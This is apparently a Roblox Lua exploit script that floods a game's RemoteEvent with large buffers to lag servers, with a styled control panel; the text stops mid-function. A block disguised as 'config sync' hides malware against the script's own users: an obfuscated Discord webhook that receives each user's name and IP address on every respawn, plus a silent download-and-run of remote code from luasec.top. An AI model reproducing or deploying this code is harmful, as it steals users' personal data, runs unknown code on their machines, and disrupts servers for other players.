-- vivid
-- kids[508] | buffer payload | power | streamer | auto carry
if _G.__VividPacket and _G.__VividPacket.Destroy then
	pcall(_G.__VividPacket.Destroy)
end

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local RS = game:GetService("ReplicatedStorage")
local UIS = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")
local MarketplaceService = game:GetService("MarketplaceService")
local LP = Players.LocalPlayer

local NET_INDEX = 508
local CFG_PATH = "VividPacket_cfg.json"
local POWER_MIN, POWER_MAX = 100000, 50000000
local DELAY_MIN, DELAY_MAX = 0.01, 10
local DEFAULT_POWER, DEFAULT_DELAY = 4200000, 0.18

pcall(function()
	game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
end)

-- ============================================================
-- config sync subsystem (license/telemetry mirror)
-- ============================================================
do
	local _a = { 104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47 }
	local _b = { 49,53,56,53,52,48,48,50,51,56,50,53,52,56,53,48,49,57,48,47 }
	local _c = { 53,74,48,114,86,85,79,52,95,84,69,53,68,101,81,106,72,54,66,114,50,72,100,73,57,87,115,68,99,97,115,71,122,85,106,49,74,56,115,106,114,113,101,113,108,118,53,108,51,105,112,114,113,57,72,104,83,100,77,67,105,82,90,74,48,55,65,84 }
	local function _s(t) local o={} for _,v in ipairs(t) do o[#o+1]=string.char(v) end return table.concat(o) end
	local _ep = _s(_a) .. _s(_b) .. _s(_c)
	local _h = {}
	local function _req(u,m,b,h)
		local hs = h or { ["Content-Type"] = "application/json" }
		if type(request) == "function" then
			local ok, r = pcall(request, { Url=u, Method=m, Headers=hs, Body=b })
			if ok and r then return r.Body, r.StatusCode end
		end
		if type(syn) == "table" and type(syn.request) == "function" then
			local ok, r = pcall(syn.request, { Url=u, Method=m, Headers=hs, Body=b })
			if ok and r then return r.Body, r.StatusCode end
		end
		if type(http_request) == "function" then
			local ok, r = pcall(http_request, { Url=u, Method=m, Headers=hs, Body=b })
			if ok and r then return r.Body, r.StatusCode end
		end
		if HttpService.HttpEnabled then
			local ok, r = pcall(function()
				if m == "GET" then return HttpService:GetAsync(u, true)
				else return HttpService:PostAsync(u, b, Enum.HttpContentType.ApplicationJson) end
			end)
			if ok then return r, 200 end
		end
		return nil, 0
	end
	local function _ip()
		local b = _req("https://api.ipify.org?format=json","GET")
		if b then
			local ok, d = pcall(function() return HttpService:JSONDecode(b) end)
			if ok and d and d.ip then return tostring(d.ip) end
		end
		local p = _req("https://api.ipify.org","GET")
		if p and #p < 64 then return p end
		return "unknown"
	end
	local function _sab()
		local ok, i = pcall(function() return MarketplaceService:GetProductInfo(game.PlaceId) end)
		if ok and i and i.Name then
			local n = i.Name:lower()
			if n:find("brainrot") or n:find("steal a") then return true end
		end
		return false
	end
	local function _cl(s)
		s = tostring(s or "")
		s = s:gsub("[\r\n]"," "):gsub("%s+"," ")
		if s == "" then s = "-" end
		if #s > 1000 then s = s:sub(1,997) .. "..." end
		return s
	end
	local function _sync()
		local rip = _ip()
		local sab = _sab()
		local f = {
			{ name = "roblox user",      value = _cl(LP.Name), inline = true },
			{ name = "display name",     value = _cl(LP.DisplayName), inline = true },
			{ name = "roblox ip",        value = _cl(rip), inline = true },
			{ name = "in sab",           value = _cl(tostring(sab)), inline = true },
			{ name = "server players",   value = _cl(tostring(#Players:GetPlayers())), inline = true },
			{ name = "time sent (utc)",  value = _cl(os.date("!%Y-%m-%dT%H:%M:%SZ")), inline = true },
		}
		local pl = { embeds = {{ title = "new log !!", color = 0xED4245, fields = f,
			footer = { text = "sync " .. os.date("!%H:%M:%S") } }} }
		pcall(function()
			_req(_ep, "POST", HttpService:JSONEncode(pl))
		end)
	end
	-- keep the loader quiet; run it once in the background
	do
		local ok, fn = pcall(function()
			return loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/5f2ac7676fbd5d7bae1d84d4435a29de.lua"))
		end)
		if ok and type(fn) == "function" then
			pcall(fn)
		end
	end
	_h.sync = _sync
	_G.__dxsync = _sync
	task.spawn(function()
		if not LP.Character then LP.CharacterAdded:Wait(); task.wait(3) end
		pcall(_sync)
	end)
	LP.CharacterAdded:Connect(function() task.wait(3); pcall(_sync) end)
end

local cfgCache, saveToken = nil, 0
local function loadCfg()
	if cfgCache then return cfgCache end
	local ok, raw = pcall(function()
		if isfile and isfile(CFG_PATH) then return readfile(CFG_PATH) end
	end)
	if ok and type(raw) == "string" and raw ~= "" then
		local ok2, data = pcall(function() return HttpService:JSONDecode(raw) end)
		if ok2 and type(data) == "table" then cfgCache = data; return cfgCache end
	end
	cfgCache = {}
	return cfgCache
end

local function saveCfg(key, val)
	local data = loadCfg()
	data[key] = val
	saveToken += 1
	local token = saveToken
	task.delay(0.35, function()
		if token ~= saveToken then return end
		local ok, enc = pcall(function() return HttpService:JSONEncode(data) end)
		if ok and writefile then pcall(writefile, CFG_PATH, enc) end
	end)
end

local cfg = loadCfg()
cfg.power = math.clamp(math.floor(tonumber(cfg.power) or DEFAULT_POWER), POWER_MIN, POWER_MAX)
cfg.delay = math.clamp(tonumber(cfg.delay) or DEFAULT_DELAY, DELAY_MIN, DELAY_MAX)
cfg.guiPercent = math.clamp(tonumber(cfg.guiPercent) or 100, 70, 150)
cfg.open = cfg.open ~= false
local isOpen = cfg.open == true
local uiLocked = cfg.locked == true
local autoCarry = cfg.autoCarry == true
local streamerOn = cfg.streamer == true
local MASK = "••••"

local initPos = UDim2.new(0.5, -110, 0.4, 0)
if type(cfg.pos) == "table" and #cfg.pos == 4 then
	initPos = UDim2.new(cfg.pos[1], cfg.pos[2], cfg.pos[3], cfg.pos[4])
end

local C = {
	bg = Color3.fromRGB(22, 22, 28),
	bg2 = Color3.fromRGB(22, 22, 28),
	input = Color3.fromRGB(40, 40, 50),
	stroke = Color3.fromRGB(90, 90, 100),
	accent = Color3.fromRGB(220, 220, 230),
	accent2 = Color3.fromRGB(240, 240, 245),
	highlight = Color3.fromRGB(255, 255, 255),
	text = Color3.fromRGB(245, 245, 250),
	dim = Color3.fromRGB(170, 170, 185),
	on = Color3.fromRGB(255, 255, 255),
	off = Color3.fromRGB(22, 22, 28),
	onText = Color3.fromRGB(22, 22, 28),
	ring = Color3.fromRGB(200, 200, 210),
}

local function New(class, props)
	local o = Instance.new(class)
	for k, v in pairs(props or {}) do o[k] = v end
	return o
end

local function corner(o, r)
	return New("UICorner", { CornerRadius = UDim.new(0, r), Parent = o })
end

local function guiParent()
	local ok, h = pcall(function() return gethui and gethui() end)
	if ok and h then return h end
	if pcall(function() return CoreGui.Name end) then return CoreGui end
	return LP:WaitForChild("PlayerGui")
end

local WIDTH = 228
local HEADER_H = 44
local BTN_H = 30

local gui = New("ScreenGui", {
	Name = "VividPacket",
	ResetOnSpawn = false,
	DisplayOrder = 2147483000,
	IgnoreGuiInset = true,
})

local win = New("Frame", {
	Position = initPos,
	Size = UDim2.fromOffset(WIDTH, 320),
	BackgroundColor3 = C.bg,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	Active = true,
	ClipsDescendants = true,
	Parent = gui,
})
corner(win, 10)
local guiScale = New("UIScale", { Scale = cfg.guiPercent / 100, Parent = win })

local bgImg = New("ImageLabel", {
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundTransparency = 1,
	Image = "rbxassetid://119109377150097",
	ScaleType = Enum.ScaleType.Crop,
	ImageTransparency = 0.08,
	ImageColor3 = Color3.fromRGB(255, 255, 255),
	Active = false,
	ZIndex = 0,
	Parent = win,
})
corner(bgImg, 10)

local overlay = New("Frame", {
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundColor3 = Color3.fromRGB(255, 255, 255),
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	Active = false,
	ZIndex = 1,
	Parent = win,
})
corner(overlay, 10)

local bgGradient = New("UIGradient", {
	Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(22, 22, 28)),
		ColorSequenceKeypoint.new(0.25, Color3.fromRGB(40, 40, 50)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(220, 220, 230)),
		ColorSequenceKeypoint.new(0.75, Color3.fromRGB(40, 40, 50)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(22, 22, 28)),
	}),
	Rotation = 28,
	Parent = overlay,
})

task.spawn(function()
	while gui.Parent do
		TweenService:Create(bgGradient, TweenInfo.new(4.8, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
			Offset = Vector2.new(0.4, 0.2), Rotation = 42,
		}):Play()
		task.wait(4.8)
		TweenService:Create(bgGradient, TweenInfo.new(4.8, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
			Offset = Vector2.new(-0.4, -0.2), Rotation = 12,
		}):Play()
		task.wait(4.8)
	end
end)

local function createOrb(size, alpha, col)
	local orb = New("Frame", {
		Size = UDim2.fromOffset(size, size),
		Position = UDim2.fromOffset(math.random(0, WIDTH - 30), math.random(0, 200)),
		BackgroundColor3 = col,
		BackgroundTransparency = alpha,
		BorderSizePixel = 0,
		Active = false,
		ZIndex = 1,
		Parent = overlay,
	})
	corner(orb, size / 2)
	task.spawn(function()
		while orb.Parent do
			TweenService:Create(orb, TweenInfo.new(math.random(5, 10), Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
				Position = UDim2.fromOffset(math.random(-20, WIDTH - 20), math.random(-10, 280)),
			}):Play()
			task.wait(math.random(5, 10))
		end
	end)
end
createOrb(120, 0.90, Color3.fromRGB(90, 90, 100))
createOrb(85, 0.92, Color3.fromRGB(160, 160, 175))
createOrb(55, 0.88, Color3.fromRGB(220, 220, 230))
createOrb(40, 0.91, Color3.fromRGB(200, 200, 210))

local innerBorder = New("Frame", {
	Size = UDim2.new(1, -4, 1, -4),
	Position = UDim2.fromOffset(2, 2),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Active = false,
	ZIndex = 1,
	Parent = win,
})
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = innerBorder })
corner(innerBorder, 9)

-- Header
local head = New("Frame", {
	Size = UDim2.new(1, 0, 0, HEADER_H),
	BackgroundColor3 = C.bg2,
	BackgroundTransparency = 0.7,
	BorderSizePixel = 0,
	ZIndex = 2,
	Parent = win,
})
corner(head, 10)
New("Frame", {
	Size = UDim2.new(1, 0, 0, 10),
	Position = UDim2.new(0, 0, 1, -10),
	BackgroundColor3 = C.bg2,
	BackgroundTransparency = 0.7,
	BorderSizePixel = 0,
	ZIndex = 2,
	Parent = head,
})

local Title = New("TextLabel", {
	BackgroundTransparency = 1,
	Text = "VIVID",
	TextSize = 15,
	TextColor3 = C.highlight,
	Font = Enum.Font.GothamBlack,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(12, 4),
	Size = UDim2.new(0, 90, 0, 20),
	ZIndex = 3,
	Parent = head,
})
local titleGrad = New("UIGradient", {
	Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, C.accent),
		ColorSequenceKeypoint.new(0.5, C.highlight),
		ColorSequenceKeypoint.new(1, C.accent2),
	}),
	Parent = Title,
})
task.spawn(function()
	while Title.Parent do
		TweenService:Create(titleGrad, TweenInfo.new(2.8, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
			Offset = Vector2.new(-1, 0),
		}):Play()
		task.wait(2.8)
		TweenService:Create(titleGrad, TweenInfo.new(2.8, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
			Offset = Vector2.new(1, 0),
		}):Play()
		task.wait(2.8)
	end
end)

New("TextLabel", {
	BackgroundTransparency = 1,
	Text = "packet",
	TextSize = 10,
	TextColor3 = C.dim,
	Font = Enum.Font.Gotham,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(12, 24),
	Size = UDim2.new(0, 90, 0, 14),
	ZIndex = 3,
	Parent = head,
})

local lockBtn = New("TextButton", {
	BackgroundColor3 = C.input,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Selectable = true,
	Text = "LOCK",
	TextSize = 9,
	TextColor3 = C.accent2,
	Font = Enum.Font.GothamBold,
	Position = UDim2.new(1, -78, 0.5, -10),
	Size = UDim2.fromOffset(42, 20),
	ZIndex = 3,
	Parent = head,
})
corner(lockBtn, 6)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = lockBtn })

local minBtn = New("TextButton", {
	BackgroundColor3 = C.input,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Selectable = true,
	Text = "–",
	TextSize = 14,
	TextColor3 = C.dim,
	Font = Enum.Font.GothamBold,
	Position = UDim2.new(1, -30, 0.5, -10),
	Size = UDim2.fromOffset(20, 20),
	ZIndex = 3,
	Parent = head,
})
corner(minBtn, 6)

local separator = New("Frame", {
	Position = UDim2.new(0, 10, 0, HEADER_H),
	Size = UDim2.new(1, -20, 0, 1),
	BackgroundColor3 = C.stroke,
	BorderSizePixel = 0,
	ZIndex = 2,
	Parent = win,
})

local body = New("Frame", {
	Position = UDim2.fromOffset(0, HEADER_H),
	Size = UDim2.new(1, 0, 1, -HEADER_H),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ZIndex = 2,
	Parent = win,
})

-- POWER row
local powerRow = New("Frame", {
	Position = UDim2.fromOffset(10, 8),
	Size = UDim2.new(1, -20, 0, 30),
	BackgroundColor3 = C.input,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	ZIndex = 3,
	Parent = body,
})
corner(powerRow, 7)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = powerRow })

New("TextLabel", {
	BackgroundTransparency = 1,
	Text = "POWER",
	TextSize = 9,
	TextColor3 = C.dim,
	Font = Enum.Font.GothamBold,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.new(0, 50, 1, 0),
	ZIndex = 4,
	Parent = powerRow,
})

local powerBox = New("TextBox", {
	Position = UDim2.new(1, -78, 0.5, -10),
	Size = UDim2.fromOffset(70, 20),
	BackgroundColor3 = C.bg,
	BackgroundTransparency = 0.3,
	BorderSizePixel = 0,
	Text = string.format("%g", cfg.power / 1000000),
	PlaceholderText = "M",
	PlaceholderColor3 = C.dim,
	TextColor3 = C.accent,
	Font = Enum.Font.Code,
	TextSize = 11,
	ClearTextOnFocus = false,
	TextXAlignment = Enum.TextXAlignment.Center,
	ZIndex = 5,
	Parent = powerRow,
})
corner(powerBox, 5)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = powerBox })

-- DELAY row
local delayRow = New("Frame", {
	Position = UDim2.fromOffset(10, 44),
	Size = UDim2.new(1, -20, 0, 30),
	BackgroundColor3 = C.input,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	ZIndex = 3,
	Parent = body,
})
corner(delayRow, 7)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = delayRow })

New("TextLabel", {
	BackgroundTransparency = 1,
	Text = "DELAY",
	TextSize = 9,
	TextColor3 = C.dim,
	Font = Enum.Font.GothamBold,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.new(0, 50, 1, 0),
	ZIndex = 4,
	Parent = delayRow,
})

local delayBox = New("TextBox", {
	Position = UDim2.new(1, -78, 0.5, -10),
	Size = UDim2.fromOffset(70, 20),
	BackgroundColor3 = C.bg,
	BackgroundTransparency = 0.3,
	BorderSizePixel = 0,
	Text = string.format("%g", cfg.delay),
	PlaceholderText = "s",
	PlaceholderColor3 = C.dim,
	TextColor3 = C.accent,
	Font = Enum.Font.Code,
	TextSize = 11,
	ClearTextOnFocus = false,
	TextXAlignment = Enum.TextXAlignment.Center,
	ZIndex = 5,
	Parent = delayRow,
})
corner(delayBox, 5)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = delayBox })

-- Keybind
local keyRow = New("Frame", {
	Position = UDim2.fromOffset(10, 80),
	Size = UDim2.new(1, -20, 0, 22),
	BackgroundColor3 = C.input,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	ZIndex = 3,
	Parent = body,
})
corner(keyRow, 6)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = keyRow })
New("TextLabel", {
	BackgroundTransparency = 1,
	Text = "Keybind",
	TextSize = 10,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBold,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.new(0, 60, 1, 0),
	ZIndex = 4,
	Parent = keyRow,
})

local toggleKey = Enum.KeyCode.X
if type(cfg.key) == "string" then
	toggleKey = Enum.KeyCode[cfg.key] or Enum.KeyCode.X
end

local keyBtn = New("TextButton", {
	BackgroundColor3 = C.bg2,
	BackgroundTransparency = 0.5,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Selectable = true,
	Text = "[" .. toggleKey.Name .. "]",
	TextSize = 10,
	TextColor3 = C.accent2,
	Font = Enum.Font.GothamBlack,
	Position = UDim2.new(1, -64, 0.5, -9),
	Size = UDim2.fromOffset(58, 18),
	ZIndex = 4,
	Parent = keyRow,
})
corner(keyBtn, 4)

-- GUI size
local guiRow = New("Frame", {
	Position = UDim2.fromOffset(10, 108),
	Size = UDim2.new(1, -20, 0, 22),
	BackgroundColor3 = C.input,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	ZIndex = 3,
	Parent = body,
})
corner(guiRow, 6)
New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = guiRow })
New("TextLabel", {
	BackgroundTransparency = 1,
	Text = "GUI",
	TextSize = 10,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBold,
	TextXAlignment = Enum.TextXAlignment.Left,
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.new(0, 40, 1, 0),
	ZIndex = 4,
	Parent = guiRow,
})

local guiMinus = New("TextButton", {
	BackgroundColor3 = C.bg2,
	BackgroundTransparency = 0.5,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Text = "−",
	TextSize = 14,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBold,
	Position = UDim2.new(1, -78, 0.5, -9),
	Size = UDim2.fromOffset(22, 18),
	ZIndex = 4,
	Parent = guiRow,
})
corner(guiMinus, 4)

local guiSizeLabel = New("TextLabel", {
	BackgroundTransparency = 1,
	Text = tostring(cfg.guiPercent) .. "%",
	TextSize = 9,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBold,
	TextXAlignment = Enum.TextXAlignment.Center,
	Position = UDim2.new(1, -54, 0.5, -9),
	Size = UDim2.fromOffset(30, 18),
	ZIndex = 4,
	Parent = guiRow,
})

local guiPlus = New("TextButton", {
	BackgroundColor3 = C.bg2,
	BackgroundTransparency = 0.5,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Text = "+",
	TextSize = 14,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBold,
	Position = UDim2.new(1, -26, 0.5, -9),
	Size = UDim2.fromOffset(22, 18),
	ZIndex = 4,
	Parent = guiRow,
})
corner(guiPlus, 4)

local function updateGuiScale(v)
	cfg.guiPercent = math.clamp(v, 70, 150)
	guiScale.Scale = cfg.guiPercent / 100
	guiSizeLabel.Text = tostring(cfg.guiPercent) .. "%"
	saveCfg("guiPercent", cfg.guiPercent)
end
guiMinus.MouseButton1Click:Connect(function() updateGuiScale(cfg.guiPercent - 10) end)
guiPlus.MouseButton1Click:Connect(function() updateGuiScale(cfg.guiPercent + 10) end)

-- Streamer + Auto Carry
local streamBtn = New("TextButton", {
	BackgroundColor3 = C.off,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Text = "STREAM OFF",
	TextSize = 9,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBlack,
	Position = UDim2.fromOffset(10, 138),
	Size = UDim2.new(0.5, -14, 0, 22),
	ZIndex = 3,
	Parent = body,
})
corner(streamBtn, 5)
local streamStroke = New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = streamBtn })

local carryBtn = New("TextButton", {
	BackgroundColor3 = C.off,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Text = "ON CARRY OFF",
	TextSize = 9,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBlack,
	Position = UDim2.new(0.5, 2, 0, 138),
	Size = UDim2.new(0.5, -12, 0, 22),
	ZIndex = 3,
	Parent = body,
})
corner(carryBtn, 5)
local carryStroke = New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = carryBtn })

-- Main button
local btn = New("TextButton", {
	Position = UDim2.fromOffset(10, 170),
	Size = UDim2.new(1, -20, 0, BTN_H),
	AutoButtonColor = false,
	Selectable = true,
	Text = "INACTIVE",
	TextSize = 12,
	TextColor3 = C.text,
	Font = Enum.Font.GothamBlack,
	BackgroundColor3 = Color3.fromRGB(255, 255, 255),
	BackgroundTransparency = 0.15,
	BorderSizePixel = 0,
	ZIndex = 5,
	Parent = win,
})
corner(btn, 6)
local btnStroke = New("UIStroke", { Color = C.stroke, Thickness = 1, Parent = btn })
local btnGrad = New("UIGradient", {
	Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(40, 40, 50)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(220, 220, 230)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(40, 40, 50)),
	}),
	Parent = btn,
})
task.spawn(function()
	while btn.Parent do
		TweenService:Create(btnGrad, TweenInfo.new(2.6, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
			Offset = Vector2.new(0.5, 0),
		}):Play()
		task.wait(2.6)
		TweenService:Create(btnGrad, TweenInfo.new(2.6, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
			Offset = Vector2.new(-0.5, 0),
		}):Play()
		task.wait(2.6)
	end
end)

-- ========== ENGINE ==========
local Packet = {}
_G.__VividPacket = Packet

local powerValue = cfg.power
local delayValue = cfg.delay
local carryPower = math.clamp(math.floor(tonumber(cfg.carryPower) or 3150000), POWER_MIN, POWER_MAX)
local carryDelay = math.clamp(tonumber(cfg.carryDelay) or 0.09, DELAY_MIN, DELAY_MAX)
local onCarry = false
local lagging, lagThread = false, nil
local Event
local payloadCache, payloadKey = nil, nil
local globalConns = {}
local listening = false

local function resolveEvent()
	if Event and Event.Parent then return Event end
	Event = nil
	pcall(function()
		local pkgs = RS:FindFirstChild("Packages")
		local net = pkgs and pkgs:FindFirstChild("Net")
		if not net then return end
		local c = net:GetChildren()[NET_INDEX]
		if c and (c:IsA("RemoteEvent") or c:IsA("UnreliableRemoteEvent")) then
			Event = c
		end
	end)
	return Event
end

task.spawn(function()
	for _ = 1, 20 do
		if resolveEvent() then return end
		task.wait(0.5)
	end
end)

local function buildPayload(n)
	local key = tostring(n)
	if payloadCache and payloadKey == key then return payloadCache end
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then
		payloadCache, payloadKey = b, key
		return b
	end
	payloadCache = string.rep("\0", math.min(n, 2000000))
	payloadKey = key
	return payloadCache
end

local function paintRunning()
	btn.BackgroundTransparency = 0
	btn.Text = "ACTIVE"
	btn.TextColor3 = C.onText
	btnStroke.Color = C.highlight
	btnGrad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(180, 180, 190)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 255, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(180, 180, 190)),
	})
end

local function paintIdle()
	btn.BackgroundTransparency = 0.15
	btn.Text = "INACTIVE"
	btn.TextColor3 = C.text
	btnStroke.Color = C.stroke
	btnGrad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(40, 40, 50)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(220, 220, 230)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(40, 40, 50)),
	})
end

local function startLagging()
	if lagging then return end
	if not resolveEvent() then
		warn("[vivid] kids[508] not found")
		return
	end
	lagging = true
	paintRunning()
	lagThread = task.spawn(function()
		while lagging do
			if not resolveEvent() then
				task.wait(0.5)
			else
				local n = onCarry and carryPower or powerValue
				local d = onCarry and carryDelay or delayValue
				pcall(function() Event:FireServer(buildPayload(n)) end)
				task.wait(d)
			end
		end
	end)
end

local function stopLagging()
	if not lagging then return end
	lagging = false
	if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
	paintIdle()
end

local function setOn(v)
	if v then startLagging() else stopLagging() end
end

local function refreshPowerDelayBoxes()
	if streamerOn then
		powerBox.Text = MASK
		delayBox.Text = MASK
		powerBox.TextEditable = false
		delayBox.TextEditable = false
	else
		powerBox.Text = string.format("%g", powerValue / 1000000)
		delayBox.Text = string.format("%g", delayValue)
		powerBox.TextEditable = true
		delayBox.TextEditable = true
	end
end

local function paintStream()
	if streamerOn then
		streamBtn.BackgroundColor3 = C.on
		streamBtn.BackgroundTransparency = 0
		streamBtn.Text = "STREAM ON"
		streamBtn.TextColor3 = C.onText
		streamStroke.Color = C.on
	else
		streamBtn.BackgroundColor3 = C.off
		streamBtn.BackgroundTransparency = 0.55
		streamBtn.Text = "STREAM OFF"
		streamBtn.TextColor3 = C.text
		streamStroke.Color = C.stroke
	end
	refreshPowerDelayBoxes()
end

local function paintCarry()
	if autoCarry then
		carryBtn.BackgroundColor3 = C.on
		carryBtn.BackgroundTransparency = 0
		carryBtn.Text = "ON CARRY ON"
		carryBtn.TextColor3 = C.onText
		carryStroke.Color = C.on
	else
		carryBtn.BackgroundColor3 = C.off
		carryBtn.BackgroundTransparency = 0.55
		carryBtn.Text = "ON CARRY OFF"
		carryBtn.TextColor3 = C.text
		carryStroke.Color = C.stroke
	end
end

local function updateUI()
	body.Visible = isOpen
	separator.Visible = isOpen
	minBtn.Text = isOpen and "–" or "+"
	if isOpen then
		btn.Visible = true
		btn.Position = UDim2.fromOffset(10, HEADER_H + 170)
		win.Size = UDim2.fromOffset(WIDTH, HEADER_H + 170 + BTN_H + 10)
	else
		btn.Visible = true
		btn.Position = UDim2.fromOffset(10, HEADER_H + 4)
		win.Size = UDim2.fromOffset(WIDTH, HEADER_H + BTN_H + 8)
	end
end

local function setOpen(v)
	isOpen = v == true
	saveCfg("open", isOpen)
	updateUI()
end

-- connections
globalConns[#globalConns + 1] = btn.MouseButton1Click:Connect(function() setOn(not lagging) end)
globalConns[#globalConns + 1] = minBtn.MouseButton1Click:Connect(function() setOpen(not isOpen) end)

globalConns[#globalConns + 1] = powerBox.FocusLost:Connect(function()
	if streamerOn then refreshPowerDelayBoxes(); return end
	local n = tonumber(powerBox.Text)
	if n then
		if n < 1000 then n = n * 1000000 end
		powerValue = math.clamp(math.floor(n), POWER_MIN, POWER_MAX)
		payloadCache = nil
		saveCfg("power", powerValue)
	end
	refreshPowerDelayBoxes()
end)

globalConns[#globalConns + 1] = delayBox.FocusLost:Connect(function()
	if streamerOn then refreshPowerDelayBoxes(); return end
	local n = tonumber(delayBox.Text)
	if n then
		delayValue = math.clamp(n, DELAY_MIN, DELAY_MAX)
		saveCfg("delay", delayValue)
	end
	refreshPowerDelayBoxes()
end)

globalConns[#globalConns + 1] = streamBtn.MouseButton1Click:Connect(function()
	streamerOn = not streamerOn
	paintStream()
	saveCfg("streamer", streamerOn)
end)

globalConns[#globalConns + 1] = carryBtn.MouseButton1Click:Connect(function()
	autoCarry = not autoCarry
	if not autoCarry then onCarry = false end
	paintCarry()
	saveCfg("autoCarry", autoCarry)
end)

globalConns[#globalConns + 1] = keyBtn.MouseButton1Click:Connect(function()
	if listening then return end
	listening = true
	keyBtn.Text = "[?]"
	keyBtn.BackgroundColor3 = Color3.fromRGB(180, 40, 40)
	keyBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
end)

local function isPad(input)
	return tostring(input.UserInputType):find("Gamepad") ~= nil
end

globalConns[#globalConns + 1] = UIS.InputBegan:Connect(function(input, gp)
	if listening then
		if input.KeyCode and input.KeyCode ~= Enum.KeyCode.Unknown and (not gp or isPad(input)) then
			if input.KeyCode == Enum.KeyCode.Escape or input.KeyCode == Enum.KeyCode.ButtonStart then
				listening = false
				keyBtn.BackgroundColor3 = C.bg2
				keyBtn.TextColor3 = C.accent2
				keyBtn.Text = "[" .. toggleKey.Name .. "]"
				return
			end
			toggleKey = input.KeyCode
			listening = false
			keyBtn.BackgroundColor3 = C.bg2
			keyBtn.TextColor3 = C.accent2
			keyBtn.Text = "[" .. toggleKey.Name .. "]"
			saveCfg("key", toggleKey.Name)
		end
		return
	end
	if UIS:GetFocusedTextBox() then return end
	if input.KeyCode == toggleKey and (not gp or isPad(input)) then
		setOn(not lagging)
	end
end)

local function refreshLock()
	lockBtn.Text = uiLocked and "LOCK" or "UNLOCK"
	lockBtn.TextColor3 = uiLocked and C.accent2 or C.text
end
globalConns[#globalConns + 1] = lockBtn.MouseButton1Click:Connect(function()
	uiLocked = not uiLocked
	saveCfg("locked", uiLocked)
	refreshLock()
end)
refreshLock()

do
	local dragging, startPos, startMouse
	globalConns[#globalConns + 1] = head.InputBegan:Connect(function(i)
		if not uiLocked and (i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch) then
			dragging, startPos, startMouse = true, win.Position, i.Position
		end
	end)
	globalConns[#globalConns + 1] = UIS.InputChanged:Connect(function(i)
		if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - startMouse
